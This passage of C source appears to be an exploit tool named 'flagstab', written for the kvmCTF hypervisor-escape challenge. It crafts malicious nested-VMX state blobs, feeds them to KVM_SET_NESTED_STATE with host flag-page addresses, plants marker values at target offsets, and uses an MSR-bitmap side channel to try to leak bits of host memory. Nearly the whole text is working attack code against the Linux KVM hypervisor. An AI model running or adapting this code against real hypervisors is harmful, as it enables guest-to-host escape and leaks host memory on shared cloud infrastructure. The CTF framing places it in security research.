	w64(blob, V12_GUEST_CR3, 0);
	w64(blob, V12_GUEST_CR4, 0);
	w64(blob, V12_GUEST_RSP, 0x3800);
	w64(blob, V12_GUEST_RIP, 0x1000);
	w64(blob, V12_GUEST_RFLAGS, 0x2);

	w32(blob, V12_PIN_BASED_VM_EXEC_CONTROL, 0);
	w32(blob, V12_CPU_BASED_VM_EXEC_CONTROL,
	    msr_bits ? 0x10000000u : 0u);             /* use MSR bitmaps */
	w32(blob, V12_EXCEPTION_BITMAP, 0);
	w32(blob, V12_VM_EXIT_CONTROLS, 0x204);       /* save dbg + 64-bit host */
	w32(blob, V12_VM_ENTRY_CONTROLS, 0);
	w32(blob, V12_SECONDARY_VM_EXEC_CONTROL, 0);

	w32(blob, V12_GUEST_CS_LIMIT, 0xffff);
	w32(blob, V12_GUEST_ES_AR_BYTES, 0x93);
	w32(blob, V12_GUEST_CS_AR_BYTES, 0x9b);
	w32(blob, V12_GUEST_SS_AR_BYTES, 0x93);
	w32(blob, V12_GUEST_DS_AR_BYTES, 0x93);
	w32(blob, V12_GUEST_LDTR_AR_BYTES, 0x10002);  /* unusable */
	w32(blob, V12_GUEST_TR_AR_BYTES, 0x83);
	w16(blob, V12_GUEST_CS_SELECTOR, 0);

	/* Plant recognizable markers in the vmcs12 reserved tail at the
	 * exact flag qword offsets inside the target pages: offset 0xc60
	 * inside the W flag page (0x5e20c60 & 0xfff), offset 0x7a0 inside
	 * the R flag page (0x63817a0 & 0xfff). If any bulk copy of this
	 * blob lands raw on a flag page (e.g. kvm_write_guest of the vmcs12
	 * to a raw vmptr), the flag qword receives PLACEHOLDER and the
	 * oracle fires. Also splash neighbors for offset error. */
	w64(blob, 0xc60, PLACEHOLDER);
	w64(blob, 0xc58, PLACEHOLDER);
	w64(blob, 0xc68, PLACEHOLDER);
	w64(blob, 0x7a0, PLACEHOLDER);
	w64(blob, 0x798, PLACEHOLDER);
	w64(blob, 0x7a8, PLACEHOLDER);
}

struct c_result {
	int io_ret;
	int io_errno;
	uint32_t exit;
	uint64_t rax, rip;
	int tmo;
};

static int set_nested_state(const uint8_t *blob, uint64_t vmxon_pa,
			    uint64_t vmcs12_pa, uint16_t nsflags)
{
	size_t total = sizeof(struct kvm_nested_state) +
		       KVM_STATE_NESTED_VMX_VMCS_SIZE;
	struct kvm_nested_state *ns = calloc(1, total);

	if (!ns)
		return -1;
	ns->flags = nsflags;
	ns->format = KVM_STATE_NESTED_FORMAT_VMX;
	ns->size = (uint32_t)total;
	ns->hdr.vmx.vmxon_pa = vmxon_pa;
	ns->hdr.vmx.vmcs12_pa = vmcs12_pa;
	if (blob)
		memcpy((uint8_t *)ns + sizeof(struct kvm_nested_state), blob,
		       KVM_STATE_NESTED_VMX_VMCS_SIZE);
	errno = 0;
	int ret = ioctl(g_vcpu_fd, KVM_SET_NESTED_STATE, ns);
	int saved = errno;
	free(ns);
	errno = saved;
	return ret;
}

/* One Phase C attempt. code: bytes copied to GPA 0x1000 for N2 to execute
 * if the nested entry succeeds. Prints the outcome. */
static struct c_result c_attempt(const char *name, const uint8_t *blob,
				 uint64_t vmxon_pa, uint64_t vmcs12_pa,
				 const uint8_t *code, size_t code_len)
{
	struct kvm_regs r;
	struct c_result cr;
	uint32_t ex = 0;
	int ret;

	memset(&cr, 0, sizeof(cr));
	if (l1_fresh() < 0) {
		printf("[C] /dev/kvm unavailable; Phase C skipped at %s\n",
		       name);
		cr.exit = 0xfffffffd;
		return cr;
	}
	if (code && code_len) {
		memset(g_ram, 0, 0x40);
		memcpy(g_ram, code, code_len);
	}
	ret = set_nested_state(blob, vmxon_pa, vmcs12_pa,
			      KVM_STATE_NESTED_GUEST_MODE |
			      KVM_STATE_NESTED_RUN_PENDING);
	cr.io_ret = ret;
	cr.io_errno = errno;
	if (ret < 0)
		printf("[C] %-10s SET_NESTED_STATE ret=%d errno=%d(%s)\n",
		       name, ret, errno, strerror(errno));

	memset(&r, 0, sizeof(r));
	r.rip = 0x1000;
	r.rsp = 0x3800;
	r.rflags = 0x2;
	(void)l1_run(&r, &ex);
	cr.exit = ex;
	cr.rax = r.rax;
	cr.rip = r.rip;
	cr.tmo = (ex == 0xffffffff);

	printf("[C] %-10s io=%d/%d exit=%s(%u) rip=0x%llx rax=0x%016llx%s\n",
	       name, ret, cr.io_errno,
	       cr.tmo ? "TIMEOUT" : exit_name(ex), ex,
	       (unsigned long long)r.rip, (unsigned long long)r.rax,
	       ret < 0 ? "" : "");

	if (!cr.tmo) {
		uint64_t sh[10] = { r.rax, r.rbx, r.rcx, r.rdx, r.rsi,
				    r.rdi, r.r8, r.r9, r.r10, r.r11 };
		shout_regs("C", sh);
	}
	l1_close();
	oracle_check("C");
	return cr;
}

static void phase_c(void)
{
	static uint8_t blob[KVM_STATE_NESTED_VMX_VMCS_SIZE];
	static uint8_t uniform[KVM_STATE_NESTED_VMX_VMCS_SIZE];
	static const uint8_t hlt_code[1] = { 0xf4 };
	struct c_result cr[7];
	int i;

	printf("=== PHASE C: directed KVM_SET_NESTED_STATE (vmcs12 field "
	       "targets) ===\n");

	/* c0: uniform fills, page-aligned raw flag-page header */
	for (int v = 0; v < 4; v++) {
		uint64_t fill = (v == 0) ? W_PA : (v == 1) ? W_PAGE :
				(v == 2) ? R_PAGE : W_VA;
		char nm[16];
		for (i = 0; i < KVM_STATE_NESTED_VMX_VMCS_SIZE / 8; i++)
			w64(uniform, i * 8, fill);
		snprintf(nm, sizeof(nm), "uni-%s",
			 v == 0 ? "W_PA" : v == 1 ? "W_PAGE" :
			 v == 2 ? "R_PAGE" : "W_VA");
		c_attempt(nm, uniform, W_PAGE, R_PAGE, hlt_code, 1);
	}

	/* c1: crafted, all address fields = W_PAGE, valid in-region header */
	craft_vmcs12(blob, W_PAGE, 0);
	cr[1] = c_attempt("craftW", blob, 0x2000, 0x3000, hlt_code, 1);

	/* c2: crafted, msr_bitmap = R_PAGE + use MSR bitmaps (read oracle) */
	craft_vmcs12(blob, W_PAGE, R_PAGE);
	cr[2] = c_attempt("craftR", blob, 0x2000, 0x3000, hlt_code, 1);

	/* c3: crafted, raw flag-page header (probe header path: a raw-used
	 * vmxon/vmptr is the classic VMCS-in-host-memory jackpot) */
	craft_vmcs12(blob, W_PAGE, 0);
	cr[3] = c_attempt("craftHW", blob, W_PAGE, R_PAGE, hlt_code, 1);

	/* c4: dead control (out-of-region, not flag) */
	craft_vmcs12(blob, CTL_DEAD, 0);
	cr[4] = c_attempt("craftDEAD", blob, 0x2000, 0x3000, hlt_code, 1);

	/* c5: valid control (in-region 0x2000: alias to our own page) */
	craft_vmcs12(blob, 0x2000, 0);
	cr[5] = c_attempt("craftVAL", blob, 0x2000, 0x3000, hlt_code, 1);

	/* c6: alternating W_PAGE/R_PAGE qwords, crafted shell */
	craft_vmcs12(blob, W_PAGE, 0);
	for (i = 0; i < KVM_STATE_NESTED_VMX_VMCS_SIZE / 8; i++)
		if (!(i & 1))
			w64(blob, i * 8, R_PAGE);
	cr[6] = c_attempt("craftALT", blob, 0x2000, 0x3000, hlt_code, 1);

	/* DIFF scan on the crafted family (flag vs DEAD, flag vs VALID) */
	for (int k = 1; k <= 3; k++) {
		int dd = (cr[k].io_ret != cr[4].io_ret) ||
			 (cr[k].io_ret == 0 && (cr[k].exit != cr[4].exit ||
			  cr[k].tmo != cr[4].tmo));
		int dv = (cr[k].io_ret != cr[5].io_ret) ||
			 (cr[k].io_ret == 0 && (cr[k].exit != cr[5].exit ||
			  cr[k].tmo != cr[5].tmo));
		if (dd || dv) {
			printf("[!] DIFF crafted c%d vs controls: io=%d "
			       "exit=%u (DEAD io=%d exit=%u, VAL io=%d "
			       "exit=%u)\n", k, cr[k].io_ret, cr[k].exit,
			       cr[4].io_ret, cr[4].exit,
			       cr[5].io_ret, cr[5].exit);
			g_anomalies++;
		}
	}
	printf("=== PHASE C COMPLETE ===\n");
}

/* ---------------- Phase D: MSR-bitmap read oracle ---------------- */

/* If any layer maps the RAW msr_bitmap field as a host physical address,
 * bitmap bytes 0..7 alias the read_flag qword, so the intercept bit for
 * MSR N is bit (N%8) of byte (N/8) of the flag. N2 WRMSR N then either
 * exits to the L1 VMM (bit=1) or passes through (bit=0). We record the
 * behavioral signature per MSR and flag any non-uniform pattern. */
static void phase_d(void)
{
	static uint8_t blob[KVM_STATE_NESTED_VMX_VMCS_SIZE];
	/* wrmsr (0f 30); hlt (f4) */
	static const uint8_t wrmsr_code[2] = { 0x0f, 0x30 };
	uint32_t exits[64];
	uint64_t rips[64];
	int variants = 0;

	printf("=== PHASE D: MSR-bitmap read oracle (msr_bitmap = R_PAGE) ===\n");

	craft_vmcs12(blob, W_PAGE, R_PAGE);

	for (int msr = 0; msr < 64; msr++) {
		struct kvm_regs r;
		uint32_t ex = 0;

		if (l1_fresh() < 0) {
			printf("[D] /dev/kvm unavailable; Phase D skipped\n");
			return;
		}
		memset(g_ram, 0, 8);
		memcpy(g_ram, wrmsr_code, 2);
		g_ram[2] = 0xf4;
		if (set_nested_state(blob, 0x2000, 0x3000,
				     KVM_STATE_NESTED_GUEST_MODE |
				     KVM_STATE_NESTED_RUN_PENDING) < 0) {
			printf("[D] SET_NESTED_STATE: %s\n", strerror(errno));
			l1_close();
			return;
		}
		memset(&r, 0, sizeof(r));
		r.rax = 0;
		r.rcx = (uint64_t)msr;
		r.rip = 0x1000;
		r.rsp = 0x3800;
		r.rflags = 0x2;
		(void)l1_run(&r, &ex);
		exits[msr] = ex;
		rips[msr] = r.rip;
		l1_close();
	}

	printf("[D] per-MSR signature (exit_reason):\n");
	for (int msr = 0; msr < 64; msr++)
		variants += (msr == 0) ? 1 : (exits[msr] != exits[0]);

	if (variants > 1) {
		printf("[!] MSRPATTERN - per-MSR behavior is NOT uniform "
		       "(possible read_flag bit leak):\n");
		for (int msr = 0; msr < 64; msr++)
			printf("[D]   msr=%2d exit=%u(0x%x) rip=0x%llx "
			       "bit=%d\n", msr, exits[msr], exits[msr],
			       (unsigned long long)rips[msr],
			       (int)((exits[msr] != exits[0])));
		g_anomalies++;
	} else {
		printf("[D] uniform signature (exit=%u for all MSRs 0..63): "
		       "no leak via this path\n", exits[0]);
	}

	/* also try the same matrix with msr_bitmap = W_PAGE (write-flag bits) */
	craft_vmcs12(blob, W_PAGE, W_PAGE);
	{
		uint32_t ex0 = 0;
		for (int msr = 0; msr < 64; msr++) {
			struct kvm_regs r;
			uint32_t ex = 0;

			if (l1_fresh() < 0)
				return;
			memset(g_ram, 0, 8);
			memcpy(g_ram, wrmsr_code, 2);
			g_ram[2] = 0xf4;
			if (set_nested_state(blob, 0x2000, 0x3000,
					     KVM_STATE_NESTED_GUEST_MODE |
					     KVM_STATE_NESTED_RUN_PENDING) < 0) {
				l1_close();
				return;
			}
			memset(&r, 0, sizeof(r));
			r.rax = 0;
			r.rcx = (uint64_t)msr;
			r.rip = 0x1000;
			r.rsp = 0x3800;
			r.rflags = 0x2;
			(void)l1_run(&r, &ex);
			if (msr == 0) {
				ex0 = ex;
			} else if (ex != ex0) {
				printf("[!] MSRPATTERN(W_PA) msr=%d exit=%u "
				       "vs %u\n", msr, ex, ex0);
				g_anomalies++;
			}
			l1_close();
		}
	}
	printf("=== PHASE D COMPLETE ===\n");
}

/* ---------------- main ---------------- */

int main(void)
{
	char buf[4096];
	FILE *f;

	setvbuf(stdout, NULL, _IOLBF, 0);

	printf("flagstab v1.1 - kvmCTF directed flag-target hail-mary\n");
	printf("W_VA=0x%016llx R_VA=0x%016llx W_PA=0x%llx R_PA=0x%llx\n",
	       (unsigned long long)W_VA, (unsigned long long)R_VA,
	       (unsigned long long)W_PA, (unsigned long long)R_PA);

	/* Phase 0: fresh per-boot address file if present (flaghunt legacy) */
	f = fopen("/root/addresses", "r");
	if (f) {
		printf("[addr] /root/addresses (fresh this boot):\n");
		while (fgets(buf, sizeof(buf), f))
			printf("[addr] %s", buf);
		fclose(f);
	}

	/* Phase A: oracle calibration, guarded for non-VM execution */
	signal(SIGILL, on_ill);
	signal(SIGSEGV, on_ill);
	if (sigsetjmp(ill_jmp, 1) == 0) {
		struct hc c = hc_probe(100);
		g_oracle_baseline = c.rax;
		printf("[A] VMCALL(100) baseline rax=0x%016llx "
		       "(expected -1 family)\n",
		       (unsigned long long)c.rax);
		c = hc_probe(999);
		printf("[A] VMCALL(999) control rax=0x%016llx\n",
		       (unsigned long long)c.rax);
	} else {
		printf("[A] SIGILL on VMCALL (%d) - not inside a VM; "
		       "oracle disabled, phases still run\n", (int)ill_hit);
		g_oracle_dead = 1;
	}
	signal(SIGILL, SIG_DFL);
	signal(SIGSEGV, SIG_DFL);
	signal(SIGALRM, on_alarm);

	oracle_check("A-fresh");
	phase_b();
	phase_c();
	phase_d();
	oracle_check("final");

	printf("flagstab done. anomalies=%d\n", g_anomalies);
	printf("Grep for '!!!' (oracle pass / placeholder / flag-shaped), "
	       "'[!] DIFF' (flag-vs-control path divergence), and "
	       "'MSRPATTERN' (read-bit leak).\n");
	return g_anomalies ? 2 : 0;
}
